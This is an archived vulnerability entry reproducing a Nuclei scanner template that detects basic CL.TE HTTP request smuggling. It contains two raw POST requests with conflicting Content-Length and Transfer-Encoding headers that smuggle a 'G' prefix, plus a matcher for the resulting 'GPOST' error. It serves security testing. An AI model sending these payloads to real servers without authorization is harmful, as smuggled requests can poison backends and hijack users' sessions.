---
title: 'cl-te-http-smuggling: Basic CL.TE - HTTP request smuggling'
cve: ''
severity: 低危
type: ''
vendor: ''
product: cl-te-http-smuggling
published: '2025-11-11'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/smuggling/cl-te-http-smuggling.yaml
biupoc_url: https://poc.biu.life/ti/bIMBrMq0_AxDWzOqBMIxLzwFBg-gkD62pLu3qzn7aMg3521_LGD_AzR6jv6q5e_rg3p4RfohVePI3Ib60V8ygl1DYfEZjZu5jUIT
references:
- https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te
- https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl
- https://www.imperva.com/learn/application-security/http-request-smuggling/
- https://sc.scomurr.com/http-request-smuggling-cl-te-vulnerability/
- https://mukibas37.medium.com/http-request-smuggling-lab-basic-cl-te-vulnerability-ce47accfd024
- https://siunam321.github.io/ctf/portswigger-labs/HTTP-Request-Smuggling/smuggling-1/
- https://www.fastly.com/learning/security/what-is-http-request-smuggling
- https://github.com/projectdiscovery/nuclei-templates/issues/4087
- https://www.youtube.com/watch?v=4S5fkKJ4SM4
- https://outpost24.com/blog/http-request-smuggling-to-hijack-user-session/
---

# cl-te-http-smuggling: Basic CL.TE - HTTP request smuggling

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bIMBrMq0_AxDWzOqBMIxLzwFBg-gkD62pLu3qzn7aMg3521_LGD_AzR6jv6q5e_rg3p4RfohVePI3Ib60V8ygl1DYfEZjZu5jUIT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：cl-te-http-smuggling
- **收录日期**：2025-11-11
- **PoC 状态**：Public

## 描述

Detected a potential CL.TE request smuggling condition where conflicting Content-Length and Transfer-Encoding headers caused the gateway and backend to parse requests differently.

## PoC

```yaml
id: cl-te-http-smuggling

info:
  name: Basic CL.TE - HTTP request smuggling
  author: pdteam,akincibor
  severity: low
  description: |
    Detected a potential CL.TE request smuggling condition where conflicting Content-Length and Transfer-Encoding headers caused the gateway and backend to parse requests differently.
  reference:
    - https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te
  metadata:
    verified: true
    max-request: 2
  tags: cl-te,smuggling,vuln

http:
  - raw:
      - |+
        POST / HTTP/1.1
        Host: {{Hostname}}
        Connection: keep-alive
        Content-Type: application/x-www-form-urlencoded
        Content-Length: 6
        Transfer-Encoding: chunked

        0

        G

      - |+
        POST / HTTP/1.1
        Host: {{Hostname}}
        Connection: keep-alive
        Content-Type: application/x-www-form-urlencoded
        Content-Length: 6
        Transfer-Encoding: chunked

        0

        G

    unsafe: true

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2, "Unrecognized method GPOST")'
# digest: 4b0a00483046022100f3227e7989497ba2c0c64e64029d60fae0bdf5ad3072075ec01cc7d44b6f43d7022100f6a0b566fbe9fdf5146e21fdda5d83214c4e82d11f94e69c416757b1aaf5296a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cl-te-http-smuggling-basic-cl-te-http-request-smuggling.yaml`](../../pocs/2025/2025_cl-te-http-smuggling-basic-cl-te-http-request-smuggling.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/smuggling/cl-te-http-smuggling.yaml
- https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te
- https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl
- https://www.imperva.com/learn/application-security/http-request-smuggling/
- https://sc.scomurr.com/http-request-smuggling-cl-te-vulnerability/
- https://mukibas37.medium.com/http-request-smuggling-lab-basic-cl-te-vulnerability-ce47accfd024
- https://siunam321.github.io/ctf/portswigger-labs/HTTP-Request-Smuggling/smuggling-1/
- https://www.fastly.com/learning/security/what-is-http-request-smuggling
- https://github.com/projectdiscovery/nuclei-templates/issues/4087
- https://www.youtube.com/watch?v=4S5fkKJ4SM4
- https://outpost24.com/blog/http-request-smuggling-to-hijack-user-session/
